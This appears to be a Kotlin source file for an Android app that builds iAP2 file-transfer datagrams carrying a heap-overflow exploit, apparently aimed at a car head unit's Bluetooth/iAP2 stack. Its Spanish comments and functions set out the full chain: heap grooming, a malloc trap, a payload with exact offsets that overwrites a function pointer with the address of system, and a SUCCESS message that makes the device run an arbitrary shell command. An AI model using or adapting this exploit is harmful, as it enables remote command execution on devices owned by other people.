package com.toyobaru.btdoor.iap2

/**
 * Datagramas FT fieles al harness privado (pc_ssh.py / pc_marker.py, VM 21-dic)
 * y al sobre wire verificado en corpus: usenocturne/iap2-rs
 * src/session/file_transfer.rs (GPL-3) — datagrama = [transfer_id][cmd][payload],
 * viaja como DATA de sesión FT; START (0x01) = creación de record en wire.
 *
 * Cadena de overflow (harness): grooming → A: setup E + first P1=1 (trampa
 * malloc(1)) → B: create adyacente detrás de A_buf → continuación a A con
 * P2>=E (clamp copia 0x7f): B+0x00=comando, B+0x38=&system (LE), B+0x58=estado 5
 * → success a B → case 5 → system(B).
 * Distribuido bajo GPL-3 (ver LICENSE en la raíz).
 */
object FtDatagram {
    const val T_DATA = 0x00
    const val T_START = 0x01
    const val T_CANCEL = 0x02
    const val T_PAUSE = 0x03
    const val T_SETUP = 0x04
    const val T_SUCCESS = 0x05
    const val T_FAILURE = 0x06
    const val T_LAST = 0x40
    const val T_FIRST = 0x80
    const val T_FIRST_AND_ONLY = 0xC0

    const val PAY_LEN = 0x7F
    const val CMD_MAX_WITH_NUL = 0x38 // 56: comando en B+0x00..B+0x37 (B+0x38 = &system)

    fun data(transferId: Int, type: Int, payload: ByteArray): ByteArray {
        val out = ByteArray(payload.size + 2)
        out[0] = (transferId and 0xFF).toByte()
        out[1] = (type and 0xFF).toByte()
        payload.copyInto(out, 2)
        return out
    }

    /** START: creación de transfer en wire (iap2-rs send_start = 2 bytes). */
    fun start(transferId: Int): ByteArray = data(transferId, T_START, ByteArray(0))

    /** SETUP: E (tamaño esperado) en BE64 — igual que setup_dg del harness. */
    fun setup(transferId: Int, e: Long): ByteArray {
        val out = ByteArray(10)
        out[0] = (transferId and 0xFF).toByte()
        out[1] = T_SETUP.toByte()
        for (i in 0 until 8) out[2 + i] = ((e shr (56 - 8 * i)) and 0xFF).toByte()
        return out
    }

    /** FIRST_DATA con P1 bytes de relleno 0x41 (trampa malloc(P1) si P1<E). */
    fun firstData(transferId: Int, p1: Int): ByteArray =
        data(transferId, T_FIRST, ByteArray(p1) { 0x41 })

    /** Datagrama de grooming: FIRST_DATA de 1 byte sin setup (E=0 → malloc(0)). */
    fun groomRecord(transferId: Int): ByteArray =
        data(transferId, T_FIRST, byteArrayOf(0x41))

    /** Continuación DATA: P2>=E cae en clamp 0xab62 y copia 0x7f bytes. */
    fun continuation(transferId: Int, pay: ByteArray): ByteArray =
        data(transferId, T_DATA, pay + byteArrayOf(0x43))

    /** SUCCESS: dispara case 5 → call [B+0x38] con rdi=B → system(). */
    fun success(transferId: Int): ByteArray = data(transferId, T_SUCCESS, ByteArray(0))

    /** null si OK; motivo de rechazo si no. Comando SIN NUL: ≤55 chars. */
    fun validateCommand(cmd: String): String? {
        if (cmd.isEmpty()) return "empty command"
        if (cmd.length + 1 > CMD_MAX_WITH_NUL) {
            return "command+NUL = ${cmd.length + 1} > $CMD_MAX_WITH_NUL (max 55 chars)"
        }
        if (cmd.any { it.code > 0x7F }) return "comando debe ser ASCII"
        return null
    }

    /**
     * Payload de overflow 0x7f bytes, offsets EXACTOS del harness:
     *  - 0x17..0x1F: header size del record B = 0x71 (LE64) — preserva el
     *    campo size del chunk malloc de B (0x70 | PREV_INUSE).
     *  - 0x1F..: comando con NUL (→ B+0x00).
     *  - 0x57..0x5F: &system LE64 (→ B+0x38).
     *  - 0x77..0x7B: estado 5 LE32 (→ B+0x58, gate del case success).
     *  - resto: relleno 0x43.
     */
    fun overflowPayload(commandWithNul: ByteArray, systemAddr: Long): ByteArray {
        require(commandWithNul.size <= CMD_MAX_WITH_NUL) {
            "comando demasiado largo: ${commandWithNul.size} > $CMD_MAX_WITH_NUL"
        }
        val pay = ByteArray(PAY_LEN) { 0x43 }
        putLe64(pay, 0x17, 0x71)
        commandWithNul.copyInto(pay, 0x1F)
        putLe64(pay, 0x57, systemAddr)
        putLe32(pay, 0x77, 5)
        return pay
    }

    private fun putLe64(b: ByteArray, off: Int, v: Long) {
        for (i in 0 until 8) b[off + i] = ((v shr (8 * i)) and 0xFF).toByte()
    }

    private fun putLe32(b: ByteArray, off: Int, v: Int) {
        for (i in 0 until 4) b[off + i] = ((v shr (8 * i)) and 0xFF).toByte()
    }
}
